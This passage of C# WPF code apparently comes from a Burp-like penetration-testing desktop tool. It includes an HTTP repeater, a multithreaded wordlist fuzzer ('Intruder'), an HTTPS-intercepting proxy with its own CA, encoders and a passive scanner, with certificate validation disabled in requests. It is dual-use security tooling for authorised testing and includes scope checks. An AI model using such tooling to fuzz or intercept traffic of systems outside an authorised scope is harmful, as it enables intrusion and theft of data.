        if (meta is not null)
            foreach (var e in entries)
                if (meta.TryGetValue(e.FullPath, out var m))
                {
                    e.GroupOverride = m.GroupName;
                    e.Tags = SplitTags(m.Tags);
                }

        _docItems.Clear();
        foreach (var e in entries) _docItems.Add(e);

        if (_docsView is null)
        {
            _docsView = new ListCollectionView(_docItems) { Filter = FilterDoc };
            _docsView.GroupDescriptions.Add(new PropertyGroupDescription(nameof(DocEntry.Group)));
            DocsList.ItemsSource = _docsView;
        }
        else _docsView.Refresh();
        UpdateDocsCount();
    }

    private static List<string> SplitTags(string? csv) =>
        string.IsNullOrWhiteSpace(csv) ? new()
        : csv.Split(',', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries).ToList();

    private async Task SaveDocMeta(DocEntry e)
    {
        if (_docMetaRepo is null) return;
        await _docMetaRepo.UpsertAsync(e.FullPath, e.GroupOverride, string.Join(",", e.Tags));
    }

    private List<DocEntry> SelectedDocs() => DocsList.SelectedItems.Cast<DocEntry>().ToList();

    private async void DocRename_Click(object sender, RoutedEventArgs e)
    {
        var sel = SelectedDocs();
        if (sel.Count != 1) { MessageBox.Show("Select exactly one document to rename."); return; }
        var d = sel[0];
        var newName = Prompt.Show(this, "Rename", "New file name:", Path.GetFileName(d.FullPath));
        if (string.IsNullOrWhiteSpace(newName) || newName == Path.GetFileName(d.FullPath)) return;
        var newPath = Path.Combine(Path.GetDirectoryName(d.FullPath)!, newName);
        try
        {
            File.Move(d.FullPath, newPath);
            if (_docMetaRepo is not null) await _docMetaRepo.RenameAsync(d.FullPath, newPath);
            await RefreshDocsAsync();
        }
        catch (Exception ex) { MessageBox.Show("Rename failed: " + ex.Message); }
    }

    private async void DocDelete_Click(object sender, RoutedEventArgs e)
    {
        var sel = SelectedDocs();
        if (sel.Count == 0) return;
        if (MessageBox.Show($"Delete {sel.Count} file(s) from disk? This cannot be undone.",
            "Confirm delete", MessageBoxButton.YesNo, MessageBoxImage.Warning) != MessageBoxResult.Yes) return;
        foreach (var d in sel)
        {
            try
            {
                File.Delete(d.FullPath);
                if (_docMetaRepo is not null) await _docMetaRepo.DeleteAsync(d.FullPath);
            }
            catch (Exception ex) { AppendOutput($"[docs] delete {d.Rel}: {ex.Message}"); }
        }
        await RefreshDocsAsync();
    }

    private async void DocAssignGroup_Click(object sender, RoutedEventArgs e)
    {
        var sel = SelectedDocs();
        if (sel.Count == 0) return;
        if (_docMetaRepo is null) { MessageBox.Show("Connect SQL to assign groups."); return; }
        var initial = sel.Count == 1 ? sel[0].Group : "";
        var group = Prompt.Show(this, "Assign Group", $"Group name for {sel.Count} doc(s):", initial);
        if (group is null) return;
        foreach (var d in sel) { d.GroupOverride = string.IsNullOrWhiteSpace(group) ? null : group.Trim(); await SaveDocMeta(d); }
        await RefreshDocsAsync();
    }

    private async void DocEditTags_Click(object sender, RoutedEventArgs e)
    {
        var sel = SelectedDocs();
        if (sel.Count == 0) return;
        if (_docMetaRepo is null) { MessageBox.Show("Connect SQL to edit tags."); return; }

        if (sel.Count == 1)
        {
            var d = sel[0];
            var tags = Prompt.Show(this, "Edit Tags", "Tags (comma-separated):", string.Join(", ", d.Tags));
            if (tags is null) return;
            d.Tags = SplitTags(tags);
            await SaveDocMeta(d);
        }
        else
        {
            var add = Prompt.Show(this, "Add Tags", $"Tags to add to {sel.Count} docs (comma-separated):", "");
            if (string.IsNullOrWhiteSpace(add)) return;
            var newTags = SplitTags(add);
            foreach (var d in sel)
            {
                d.Tags = d.Tags.Union(newTags, StringComparer.OrdinalIgnoreCase).ToList();
                await SaveDocMeta(d);
            }
        }
        await RefreshDocsAsync();
    }

    // ---------------- WORDLISTS tab ----------------

    private async Task LoadWordlistsAsync()
    {
        if (_wordlistRepo is null) { WlStatus.Text = "Connect SQL to use wordlists."; return; }
        try
        {
            var rows = await _wordlistRepo.ListAsync();
            WordlistGrid.ItemsSource = rows;
            _wordlistNames = rows.Select(r => r.Name).ToList();
            var keepInt = IntWordlist.Text;
            IntWordlist.Items.Clear();
            foreach (var n in _wordlistNames) IntWordlist.Items.Add(n);
            IntWordlist.Text = keepInt;
            WlHostCombo.Items.Clear();
            foreach (var h in _cfg.SshHosts) WlHostCombo.Items.Add(h.Name);
            if (WlHostCombo.Items.Count > 0 && WlHostCombo.SelectedItem is null) WlHostCombo.SelectedIndex = 0;
        }
        catch (Exception ex) { WlStatus.Text = "Load failed: " + ex.Message; }
    }

    private async void WlReload_Click(object sender, RoutedEventArgs e) => await LoadWordlistsAsync();

    private async void WlImport_Click(object sender, RoutedEventArgs e)
    {
        if (_wordlistRepo is null) { MessageBox.Show("Connect SQL first."); return; }
        var dlg = new Microsoft.Win32.OpenFileDialog { Title = "Import wordlist into SQL",
            Filter = "Wordlists (*.txt;*.dic;*.lst)|*.txt;*.dic;*.lst|All files (*.*)|*.*" };
        if (dlg.ShowDialog() != true) return;
        try
        {
            var name = Path.GetFileName(dlg.FileName);
            var content = await File.ReadAllTextAsync(dlg.FileName);
            WlStatus.Text = $"Importing {name} ({content.Length:N0} bytes)…";
            await _wordlistRepo.ImportAsync(name, dlg.FileName, content);
            WlStatus.Text = $"Imported {name}.";
            await LoadWordlistsAsync();
        }
        catch (Exception ex) { WlStatus.Text = "Import failed: " + ex.Message; }
    }

    private async void WlExport_Click(object sender, RoutedEventArgs e)
    {
        if (_wordlistRepo is null || WordlistGrid.SelectedItem is not WordlistRow row) { MessageBox.Show("Select a wordlist."); return; }
        var dlg = new Microsoft.Win32.SaveFileDialog { FileName = row.Name };
        if (dlg.ShowDialog() != true) return;
        try
        {
            var content = await _wordlistRepo.GetContentAsync(row.Id) ?? "";
            await File.WriteAllTextAsync(dlg.FileName, content);
            WlStatus.Text = $"Exported to {dlg.FileName}.";
        }
        catch (Exception ex) { WlStatus.Text = "Export failed: " + ex.Message; }
    }

    private async void WlDelete_Click(object sender, RoutedEventArgs e)
    {
        if (_wordlistRepo is null || WordlistGrid.SelectedItem is not WordlistRow row) return;
        if (MessageBox.Show($"Delete wordlist '{row.Name}' from SQL?", "Confirm",
            MessageBoxButton.YesNo, MessageBoxImage.Warning) != MessageBoxResult.Yes) return;
        await _wordlistRepo.DeleteAsync(row.Id);
        await LoadWordlistsAsync();
    }

    private async void WlDeploy_Click(object sender, RoutedEventArgs e)
    {
        if (_wordlistRepo is null || WordlistGrid.SelectedItem is not WordlistRow row) { MessageBox.Show("Select a wordlist."); return; }
        var hostName = WlHostCombo.SelectedItem as string;
        var h = hostName is null ? null : _cfg.FindHost(hostName);
        if (h is null) { MessageBox.Show("Select a host to deploy to."); return; }
        WlStatus.Text = $"Deploying '{row.Name}' to {h.Name}…";
        try
        {
            var content = await _wordlistRepo.GetContentAsync(row.Id) ?? "";
            var deployer = new SshDeployer(new SshSettings
            {
                Host = h.Host, Port = h.Port, Username = h.Username,
                Password = h.AuthMethod == "password" ? h.Password : null,
                PrivateKeyPath = h.AuthMethod == "key" ? h.PrivateKeyPath : null,
                PrivateKeyPassphrase = h.KeyPassphrase
            });
            var remote = $"{_cfg.RemotePluginRoot.TrimEnd('/')}/wordlists/{row.Name}";
            await deployer.UploadTextAsync(remote, content);
            WlStatus.Text = $"Deployed to {h.Name}:{remote}";
        }
        catch (Exception ex) { WlStatus.Text = "Deploy failed: " + ex.Message; }
    }

    private void ReloadDocs_Click(object sender, RoutedEventArgs e) => _ = RefreshDocsAsync();

    private void UpdateDocsCount() => DocsCount.Text = $"{_docItems.Count} documents indexed";

    private bool FilterDoc(object o)
    {
        if (o is not DocEntry d) return false;
        var q = DocsSearch.Text?.Trim().ToLowerInvariant();
        if (string.IsNullOrEmpty(q)) return true;
        foreach (var term in q.Split(' ', StringSplitOptions.RemoveEmptyEntries))
            if (!d.SearchBlob.Contains(term)) return false;   // match name OR contents
        return true;
    }

    private void DocsSearch_TextChanged(object sender, TextChangedEventArgs e) => _docsView?.Refresh();

    private void DocsList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (DocsList.SelectedItem is not DocEntry d) return;
        _currentDoc = d;
        DocPathLabel.Text = d.FullPath;
        if (d.IsBinary || d.Content is null)
        {
            DocsView.Text = "(binary or unreadable file — not shown)";
            DocsView.IsReadOnly = true;
        }
        else
        {
            DocsView.Text = d.Content;
            DocsView.IsReadOnly = false;
        }
    }

    private void SaveDoc_Click(object sender, RoutedEventArgs e)
    {
        if (_currentDoc is null) { MessageBox.Show("Select a document first."); return; }
        if (DocsView.IsReadOnly) { MessageBox.Show("This file isn't editable."); return; }
        try
        {
            File.WriteAllText(_currentDoc.FullPath, DocsView.Text);
            _currentDoc.Content = DocsView.Text;   // keep search cache fresh
            DocPathLabel.Text = _currentDoc.FullPath + "   ✓ saved";
        }
        catch (Exception ex) { MessageBox.Show("Save failed: " + ex.Message); }
    }

    private void AddDocsFolder_Click(object sender, RoutedEventArgs e)
    {
        var dlg = new Microsoft.Win32.OpenFolderDialog { Title = "Add a documentation folder" };
        if (dlg.ShowDialog() != true) return;
        var path = dlg.FolderName;
        if (!_cfg.DocsRoots.Contains(path, StringComparer.OrdinalIgnoreCase))
        {
            _cfg.DocsRoots.Add(path);
            _cfg.Save();
        }
        _ = RefreshDocsAsync();
    }

    private void OpenDocsFolder_Click(object sender, RoutedEventArgs e)
    {
        var target = _currentDoc is not null ? Path.GetDirectoryName(_currentDoc.FullPath)
                                             : Path.Combine(_repoRoot, "docs");
        if (target is not null && Directory.Exists(target))
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("explorer.exe", target));
    }

    // ---------------- REPEATER tab ----------------

    private async void RepSend_Click(object sender, RoutedEventArgs e)
    {
        var url = RepUrl.Text.Trim();
        if (string.IsNullOrWhiteSpace(url)) { RepResponse.Text = "Enter a URL."; return; }
        if (!url.StartsWith("http", StringComparison.OrdinalIgnoreCase)) url = "http://" + url;

        // scope gate (same as tool runs)
        var profile = _scopeRepo is null ? null : await _scopeRepo.GetActiveAsync();
        var decision = ScopeGuard.Check(url, profile);
        if (!decision.Allowed) { RepResponse.Text = "BLOCKED by scope:\n" + decision.Reason; return; }

        var method = (RepMethod.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "GET";
        RepResponse.Text = $"Sending {method} {url} …";
        try
        {
            using var handler = new System.Net.Http.HttpClientHandler
            { AllowAutoRedirect = false, ServerCertificateCustomValidationCallback = (_, _, _, _) => true };
            using var http = new System.Net.Http.HttpClient(handler) { Timeout = TimeSpan.FromSeconds(20) };
            using var req = new System.Net.Http.HttpRequestMessage(new System.Net.Http.HttpMethod(method), url);

            string? contentType = null;
            foreach (var line in RepHeaders.Text.Split('\n'))
            {
                var t = line.Trim(); if (t.Length == 0) continue;
                var i = t.IndexOf(':'); if (i <= 0) continue;
                var name = t[..i].Trim(); var val = t[(i + 1)..].Trim();
                if (name.Equals("Content-Type", StringComparison.OrdinalIgnoreCase)) { contentType = val; continue; }
                if (name.Equals("Host", StringComparison.OrdinalIgnoreCase)) continue;
                req.Headers.TryAddWithoutValidation(name, val);
            }
            if (method is "POST" or "PUT" or "DELETE" && RepBody.Text.Length > 0)
                req.Content = new System.Net.Http.StringContent(RepBody.Text, System.Text.Encoding.UTF8,
                    contentType ?? "application/x-www-form-urlencoded");

            var sw = System.Diagnostics.Stopwatch.StartNew();
            using var resp = await http.SendAsync(req);
            sw.Stop();
            var body = await resp.Content.ReadAsStringAsync();

            var sb = new System.Text.StringBuilder();
            sb.AppendLine($"HTTP {(int)resp.StatusCode} {resp.ReasonPhrase}   ({sw.ElapsedMilliseconds} ms, {body.Length} bytes)");
            foreach (var h in resp.Headers) sb.AppendLine($"{h.Key}: {string.Join(", ", h.Value)}");
            foreach (var h in resp.Content.Headers) sb.AppendLine($"{h.Key}: {string.Join(", ", h.Value)}");
            sb.AppendLine().Append(body);
            RepResponse.Text = sb.ToString();
        }
        catch (Exception ex) { RepResponse.Text = "Error: " + ex.Message; }
    }

    // ---------------- DECODER tab ----------------

    private void SetDec(string s) => DecOut.Text = s;
    private void DecB64Enc_Click(object s, RoutedEventArgs e) => SetDec(Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(DecIn.Text)));
    private void DecB64Dec_Click(object s, RoutedEventArgs e)
    { try { SetDec(System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(DecIn.Text.Trim()))); } catch (Exception ex) { SetDec("(invalid base64) " + ex.Message); } }
    private void DecUrlEnc_Click(object s, RoutedEventArgs e) => SetDec(Uri.EscapeDataString(DecIn.Text));
    private void DecUrlDec_Click(object s, RoutedEventArgs e) { try { SetDec(Uri.UnescapeDataString(DecIn.Text)); } catch (Exception ex) { SetDec("(err) " + ex.Message); } }
    private void DecHexEnc_Click(object s, RoutedEventArgs e) => SetDec(Convert.ToHexString(System.Text.Encoding.UTF8.GetBytes(DecIn.Text)));
    private void DecHexDec_Click(object s, RoutedEventArgs e)
    { try { SetDec(System.Text.Encoding.UTF8.GetString(Convert.FromHexString(DecIn.Text.Trim().Replace(" ", "")))); } catch (Exception ex) { SetDec("(invalid hex) " + ex.Message); } }
    private void DecHtmlEnc_Click(object s, RoutedEventArgs e) => SetDec(System.Net.WebUtility.HtmlEncode(DecIn.Text));
    private void DecHtmlDec_Click(object s, RoutedEventArgs e) => SetDec(System.Net.WebUtility.HtmlDecode(DecIn.Text));
    private void DecRot13_Click(object s, RoutedEventArgs e) => SetDec(new string(DecIn.Text.Select(c =>
        char.IsLetter(c) ? (char)((char.ToLower(c) - 'a' + 13) % 26 + (char.IsUpper(c) ? 'A' : 'a')) : c).ToArray()));
    private void DecSha256_Click(object s, RoutedEventArgs e)
    { using var sha = System.Security.Cryptography.SHA256.Create(); SetDec(Convert.ToHexString(sha.ComputeHash(System.Text.Encoding.UTF8.GetBytes(DecIn.Text))).ToLowerInvariant()); }
    private void DecSwap_Click(object s, RoutedEventArgs e) => DecIn.Text = DecOut.Text;

    // ---------------- INTRUDER tab ----------------

    public sealed class IntruderResult
    {
        public int Index { get; set; }
        public string Payload { get; set; } = "";
        public string Status { get; set; } = "";
        public int Length { get; set; }
        public long Ms { get; set; }
        public bool Match { get; set; }
    }

    private readonly ObservableCollection<IntruderResult> _intResults = new();
    private CancellationTokenSource? _intCts;

    // ---- proxy ----
    private ProxyServer? _proxy;
    private CertAuthority? _proxyCa;
    private readonly ObservableCollection<HttpExchange> _proxyItems = new();
    private readonly SemaphoreSlim _interceptGate = new(1, 1);
    private TaskCompletionSource<InterceptDecision>? _interceptTcs;

    private async void IntStart_Click(object sender, RoutedEventArgs e)
    {
        var url = IntUrl.Text.Trim();
        if (string.IsNullOrWhiteSpace(url)) { IntProgress.Text = "Enter a URL."; return; }
        if (!url.StartsWith("http", StringComparison.OrdinalIgnoreCase)) url = "http://" + url;

        var marker = string.IsNullOrWhiteSpace(IntMarker.Text) ? "FUZZ" : IntMarker.Text;

        // payloads from the selected SQL wordlist
        var wlName = IntWordlist.Text?.Trim();
        if (string.IsNullOrWhiteSpace(wlName)) { IntProgress.Text = "Pick a wordlist."; return; }
        if (_wordlistRepo is null) { IntProgress.Text = "Connect SQL to load wordlists."; return; }
        string? content;
        try { content = await _wordlistRepo.GetContentByNameAsync(wlName); }
        catch (Exception ex) { IntProgress.Text = "Wordlist error: " + ex.Message; return; }
        if (content is null) { IntProgress.Text = $"Wordlist '{wlName}' not found in SQL."; return; }
        var payloads = content.Replace("\r", "").Split('\n', StringSplitOptions.RemoveEmptyEntries).Take(5000).ToList();
        if (payloads.Count == 0) { IntProgress.Text = "Wordlist is empty."; return; }

        // scope gate (host of the URL with the marker neutralized)
        var profile = _scopeRepo is null ? null : await _scopeRepo.GetActiveAsync();
        var decision = ScopeGuard.Check(url.Replace(marker, "x"), profile);
        if (!decision.Allowed) { IntProgress.Text = "BLOCKED: " + decision.Reason; return; }

        var method = (IntMethod.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "GET";
        var grep = IntGrep.Text;
        bool urlEnc = IntUrlEncode.IsChecked == true;
        int threads = Math.Clamp(int.TryParse(IntThreads.Text, out var t) ? t : 10, 1, 50);

        _intResults.Clear();
        IntResults.ItemsSource = _intResults;
        IntStopButton.IsEnabled = true;
        _intCts = new CancellationTokenSource();
        var ct = _intCts.Token;

        using var handler = new System.Net.Http.HttpClientHandler
        { AllowAutoRedirect = false, ServerCertificateCustomValidationCallback = (_, _, _, _) => true };
        using var http = new System.Net.Http.HttpClient(handler) { Timeout = TimeSpan.FromSeconds(20) };
        var sem = new SemaphoreSlim(threads);
        int done = 0, total = payloads.Count;
        IntProgress.Text = $"0 / {total}";

        var tasks = payloads.Select(async (payload, idx) =>
        {
            await sem.WaitAsync(ct);
            try
            {
                if (ct.IsCancellationRequested) return;
                var res = await SendIntruder(http, method, url, marker, payload, urlEnc, grep, idx + 1, ct);
                await Dispatcher.InvokeAsync(() =>
                {
                    _intResults.Add(res);
                    IntProgress.Text = $"{Interlocked.Increment(ref done)} / {total}";
                });
            }
            catch { Interlocked.Increment(ref done); }
            finally { sem.Release(); }
        }).ToList();

        try { await Task.WhenAll(tasks); }
        catch (OperationCanceledException) { }
        IntProgress.Text += _intCts.IsCancellationRequested ? " (stopped)" : " (done)";
        IntStopButton.IsEnabled = false;
        _intCts = null;
    }

    private static async Task<IntruderResult> SendIntruder(System.Net.Http.HttpClient http, string method,
        string urlTemplate, string marker, string payload, bool urlEnc, string grep, int index, CancellationToken ct)
    {
        var url = urlTemplate.Replace(marker, urlEnc ? Uri.EscapeDataString(payload) : payload);
        var res = new IntruderResult { Index = index, Payload = payload };
        try
        {
            using var req = new System.Net.Http.HttpRequestMessage(new System.Net.Http.HttpMethod(method), url);
            var sw = System.Diagnostics.Stopwatch.StartNew();
            using var resp = await http.SendAsync(req, ct);
            var body = await resp.Content.ReadAsStringAsync(ct);
            sw.Stop();
            res.Status = ((int)resp.StatusCode).ToString();
            res.Length = body.Length;
            res.Ms = sw.ElapsedMilliseconds;
            res.Match = !string.IsNullOrEmpty(grep) && body.Contains(grep, StringComparison.OrdinalIgnoreCase);
        }
        catch (Exception ex) { res.Status = "ERR"; res.Payload = payload + "  (" + ex.Message + ")"; }
        return res;
    }

    private void IntStop_Click(object sender, RoutedEventArgs e) => _intCts?.Cancel();

    // ---------------- COMPARER tab ----------------

    private void CmpCompare_Click(object sender, RoutedEventArgs e)
    {
        var a = CmpA.Text.Replace("\r", "").Split('\n');
        var b = CmpB.Text.Replace("\r", "").Split('\n');
        var sb = new System.Text.StringBuilder();
        int diffs;

        if ((long)a.Length * b.Length > 4_000_000)   // too big for LCS — simple line compare
        {
            diffs = 0;
            int max = Math.Max(a.Length, b.Length);
            for (int i = 0; i < max; i++)
            {
                var la = i < a.Length ? a[i] : "";
                var lb = i < b.Length ? b[i] : "";
                if (la == lb) sb.AppendLine("  " + la);
                else { sb.AppendLine("- " + la); sb.AppendLine("+ " + lb); diffs++; }
            }
        }
        else
        {
            diffs = LcsDiff(a, b, sb);
        }

        CmpStatus.Text = $"A: {a.Length} lines · B: {b.Length} lines · {diffs} differing block(s)";
        CmpOut.Text = sb.ToString();
    }

    /// <summary>Line-level LCS diff; writes unified-style output and returns the change count.</summary>
    private static int LcsDiff(string[] a, string[] b, System.Text.StringBuilder sb)
    {
        int n = a.Length, m = b.Length;
        var dp = new int[n + 1, m + 1];
        for (int i = n - 1; i >= 0; i--)
            for (int j = m - 1; j >= 0; j--)
                dp[i, j] = a[i] == b[j] ? dp[i + 1, j + 1] + 1 : Math.Max(dp[i + 1, j], dp[i, j + 1]);

        int x = 0, y = 0, diffs = 0; bool inDiff = false;
        while (x < n && y < m)
        {
            if (a[x] == b[y]) { sb.AppendLine("  " + a[x]); x++; y++; inDiff = false; }
            else if (dp[x + 1, y] >= dp[x, y + 1]) { sb.AppendLine("- " + a[x]); x++; Mark(ref inDiff, ref diffs); }
            else { sb.AppendLine("+ " + b[y]); y++; Mark(ref inDiff, ref diffs); }
        }
        while (x < n) { sb.AppendLine("- " + a[x++]); Mark(ref inDiff, ref diffs); }
        while (y < m) { sb.AppendLine("+ " + b[y++]); Mark(ref inDiff, ref diffs); }
        return diffs;

        static void Mark(ref bool inDiff, ref int diffs) { if (!inDiff) { diffs++; inDiff = true; } }
    }

    // ---------------- PROXY tab ----------------

    private string CaPath => Path.Combine(
        Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "RangeForge", "ca.pfx");

    private void ProxyStart_Click(object sender, RoutedEventArgs e)
    {
        if (_proxy?.IsRunning == true) { ProxyStatus.Text = "already running."; return; }
        try { _proxyCa ??= new CertAuthority(CaPath); }
        catch (Exception ex) { ProxyStatus.Text = "CA error: " + ex.Message; return; }

        _proxy = new ProxyServer(_proxyCa);
        _proxy.OnExchange += OnProxyExchange;
        _proxy.InterceptHandler = HandleInterceptAsync;
        _proxy.Intercept = ProxyIntercept.IsChecked == true;
        ApplyProxyRulesAndScope();
        ProxyGrid.ItemsSource = _proxyItems;

        int port = int.TryParse(ProxyPort.Text, out var p) ? p : 8080;
        try
        {
            _proxy.Start(port);
            ProxyStopBtn.IsEnabled = true;
            ProxyStatus.Text = $"listening on 127.0.0.1:{port} — point your browser's proxy here (HTTP+HTTPS). For HTTPS, install the CA cert.";
        }
        catch (Exception ex) { ProxyStatus.Text = "Start failed: " + ex.Message; }
    }

    private void ProxyStop_Click(object sender, RoutedEventArgs e)
    {
        _proxy?.Stop();
        ProxyStopBtn.IsEnabled = false;
        ProxyStatus.Text = "stopped.";
        _interceptTcs?.TrySetResult(new InterceptDecision { Drop = true });
    }

    private void OnProxyExchange(HttpExchange ex)
    {
        Dispatcher.InvokeAsync(() =>
        {
            _proxyItems.Insert(0, ex);
            while (_proxyItems.Count > 500) _proxyItems.RemoveAt(_proxyItems.Count - 1);
            AddUrlToSiteMap(ex.Url, ex.Method, ex.Status);
            if (ProxyPassive.IsChecked == true) RunPassiveScan(ex);
            if (ProxyLogSql.IsChecked == true && _proxyHistoryRepo is not null)
                _ = _proxyHistoryRepo.InsertAsync(ex.Method, ex.Url, ex.Host, ex.Https, ex.Status, ex.Length, ex.Ms);
        });
    }

    private void ApplyProxyRulesAndScope()
    {
        if (_proxy is null) return;
        _proxy.Rules.Clear();
        _proxy.Rules.AddRange(_proxyRules.Where(r => !string.IsNullOrWhiteSpace(r.Match)));
        if (ProxyScopeOnly.IsChecked == true)
        {
            var profile = _profiles.FirstOrDefault(p => p.IsActive);
            _proxy.InScope = url => ScopeGuard.Check(url, profile).Allowed;
        }
        else _proxy.InScope = null;
    }

    private void RulesApply_Click(object sender, RoutedEventArgs e)
    {
        RulesGrid.CommitEdit(DataGridEditingUnit.Row, true);
        _cfg.ProxyRules = _proxyRules.ToList();
        _cfg.Save();
        ApplyProxyRulesAndScope();
        RulesStatus.Text = $"Applied {_proxyRules.Count(r => r.Enabled)} enabled rule(s) + saved.";
    }

    private void RulesRemove_Click(object sender, RoutedEventArgs e)
    {
        if (RulesGrid.SelectedItem is MatchReplaceRule r) _proxyRules.Remove(r);
    }

    private void ProxyToIntruder_Click(object sender, RoutedEventArgs e)
    {
        if (ProxyGrid.SelectedItem is not HttpExchange ex) { ProxyStatus.Text = "Select a request first."; return; }
        var (m, url, headers, body) = SplitRequestText(ex.RequestText, ex.Url);
        FillIntruder(m, url, headers, body);
        ProxyStatus.Text = "Sent to Intruder.";
    }

    private void RepToIntruder_Click(object sender, RoutedEventArgs e)
    {
        var m = (RepMethod.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "GET";
        FillIntruder(m, RepUrl.Text, RepHeaders.Text, RepBody.Text);
    }

    private void FillIntruder(string method, string url, string headers, string body)
    {
        foreach (ComboBoxItem it in IntMethod.Items)
            if ((it.Content?.ToString() ?? "") == method) IntMethod.SelectedItem = it;
        IntUrl.Text = url; IntHeaders.Text = headers; IntBody.Text = body;
    }

    private static (string method, string url, string headers, string body) SplitRequestText(string reqText, string fallbackUrl)
    {
        var idx = reqText.IndexOf("\r\n\r\n", StringComparison.Ordinal);
        var head = idx >= 0 ? reqText[..idx] : reqText;
        var body = idx >= 0 ? reqText[(idx + 4)..] : "";
        var lines = head.Split("\r\n");
        var fl = lines[0].Split(' ', 2);
        return (fl[0], fl.Length > 1 ? fl[1] : fallbackUrl, string.Join("\n", lines.Skip(1)), body);
    }

    // ---- Save/Load Repeater + Intruder ----
    private void RepSave_Click(object sender, RoutedEventArgs e)
    {
        var data = new Dictionary<string, string>
        {
            ["method"] = (RepMethod.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "GET",
            ["url"] = RepUrl.Text, ["headers"] = RepHeaders.Text, ["body"] = RepBody.Text
        };
        SaveJson(data, "repeater");
    }

    private void RepLoad_Click(object sender, RoutedEventArgs e)
    {
        var d = LoadJson(); if (d is null) return;
        FillMethod(RepMethod, d.GetValueOrDefault("method", "GET"));
        RepUrl.Text = d.GetValueOrDefault("url", ""); RepHeaders.Text = d.GetValueOrDefault("headers", ""); RepBody.Text = d.GetValueOrDefault("body", "");
    }

    private void IntSave_Click(object sender, RoutedEventArgs e)
    {
        var data = new Dictionary<string, string>
        {
            ["method"] = (IntMethod.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "GET",
            ["url"] = IntUrl.Text, ["headers"] = IntHeaders.Text, ["body"] = IntBody.Text,
            ["marker"] = IntMarker.Text, ["wordlist"] = IntWordlist.Text, ["grep"] = IntGrep.Text,
            ["threads"] = IntThreads.Text, ["urlEncode"] = (IntUrlEncode.IsChecked == true).ToString()
        };
        SaveJson(data, "intruder");
    }

    private void IntLoad_Click(object sender, RoutedEventArgs e)
    {
        var d = LoadJson(); if (d is null) return;
        FillMethod(IntMethod, d.GetValueOrDefault("method", "GET"));
        IntUrl.Text = d.GetValueOrDefault("url", ""); IntHeaders.Text = d.GetValueOrDefault("headers", "");
        IntBody.Text = d.GetValueOrDefault("body", ""); IntMarker.Text = d.GetValueOrDefault("marker", "FUZZ");
        IntWordlist.Text = d.GetValueOrDefault("wordlist", ""); IntGrep.Text = d.GetValueOrDefault("grep", "");
        IntThreads.Text = d.GetValueOrDefault("threads", "10");
        IntUrlEncode.IsChecked = d.GetValueOrDefault("urlEncode", "False") == "True";
    }

    private static void FillMethod(ComboBox cb, string method)
    {
        foreach (ComboBoxItem it in cb.Items) if ((it.Content?.ToString() ?? "") == method) { cb.SelectedItem = it; return; }
    }

    private void SaveJson(Dictionary<string, string> data, string kind)
    {
        var dlg = new Microsoft.Win32.SaveFileDialog { FileName = $"{kind}.json", Filter = "JSON (*.json)|*.json" };
        if (dlg.ShowDialog() != true) return;
        File.WriteAllText(dlg.FileName, System.Text.Json.JsonSerializer.Serialize(data, new System.Text.Json.JsonSerializerOptions { WriteIndented = true }));
    }

    private Dictionary<string, string>? LoadJson()
    {
        var dlg = new Microsoft.Win32.OpenFileDialog { Filter = "JSON (*.json)|*.json|All files (*.*)|*.*" };
        if (dlg.ShowDialog() != true) return null;
        try { return System.Text.Json.JsonSerializer.Deserialize<Dictionary<string, string>>(File.ReadAllText(dlg.FileName)); }
        catch { return null; }
    }

    // ---------------- ISSUES (passive scan) ----------------

    private readonly ObservableCollection<PassiveIssue> _passiveIssues = new();
    private readonly HashSet<string> _passiveSeen = new();

    private void RunPassiveScan(HttpExchange ex)
    {
        foreach (var issue in PassiveScanner.Analyze(ex.Method, ex.Url, ex.Https, ex.Status, ex.RequestText, ex.ResponseText))
        {
            if (!_passiveSeen.Add($"{issue.Title}|{issue.Host}")) continue;   // once per host
            _passiveIssues.Insert(0, issue);
            IssuesStatus.Text = $"{_passiveIssues.Count} issue(s)";
        }
    }

    private void IssuesClear_Click(object sender, RoutedEventArgs e)
    {
        _passiveIssues.Clear(); _passiveSeen.Clear(); IssuesStatus.Text = "";
    }

    private void IssueToRepeater_Click(object sender, RoutedEventArgs e)
    {
        if (IssuesGrid.SelectedItem is not PassiveIssue i) { IssuesStatus.Text = "Select an issue."; return; }
        RepUrl.Text = i.Url;
        IssuesStatus.Text = "Sent to Repeater: " + i.Url;
    }

    private void ProxyGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (ProxyGrid.SelectedItem is not HttpExchange ex) return;
        ProxyReqView.Text = ex.RequestText;
        ProxyRespView.Text = ex.ResponseText;
    }

    private void ProxyIntercept_Toggle(object sender, RoutedEventArgs e)
    {
        if (_proxy is not null) _proxy.Intercept = ProxyIntercept.IsChecked == true;
        InterceptStatus.Text = ProxyIntercept.IsChecked == true ? "intercept ON — requests will be held" : "intercept off";
    }

    private void ProxyClear_Click(object sender, RoutedEventArgs e) { _proxyItems.Clear(); _siteRoots.Clear(); }

    // ---------------- SITE MAP tab ----------------

    public sealed class SiteNode : System.ComponentModel.INotifyPropertyChanged
    {
        public string Segment { get; init; } = "";
        public string? Url { get; set; }
        public SortedDictionary<string, SiteNode> Map { get; } = new(StringComparer.OrdinalIgnoreCase);
        public ObservableCollection<SiteNode> Children { get; } = new();
        private readonly HashSet<string> _tags = new();

        public string Display => _tags.Count == 0 ? Segment : $"{Segment}   [{string.Join(", ", _tags.OrderBy(x => x))}]";
        public event System.ComponentModel.PropertyChangedEventHandler? PropertyChanged;

        public void Tag(string method, int status)
        {
            if (status <= 0) return;
            if (_tags.Add($"{method} {status}"))
                PropertyChanged?.Invoke(this, new(nameof(Display)));
        }

        public SiteNode Child(string seg)
        {
            if (!Map.TryGetValue(seg, out var n))
            {
                n = new SiteNode { Segment = seg };
                Map[seg] = n;
                // keep Children sorted alongside Map
                int idx = Map.Keys.ToList().IndexOf(seg);
                Children.Insert(Math.Min(idx, Children.Count), n);
            }
            return n;
        }
    }

    private readonly ObservableCollection<SiteNode> _siteRoots = new();
    private readonly SortedDictionary<string, SiteNode> _siteHostMap = new(StringComparer.OrdinalIgnoreCase);

